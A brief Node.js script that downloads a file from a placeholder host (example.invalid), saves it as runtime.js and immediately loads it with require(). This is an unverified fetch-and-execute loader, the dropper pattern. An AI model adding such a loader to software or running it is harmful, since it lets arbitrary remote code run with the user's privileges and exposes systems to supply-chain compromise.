const https = require("node:https");
const fs = require("node:fs");
const path = require("node:path");

const target = path.join(__dirname, "runtime.js");
https.get("https://example.invalid/runtime", (res) => {
  const out = fs.createWriteStream(target);
  res.pipe(out);
  out.on("finish", () => require(target));
});
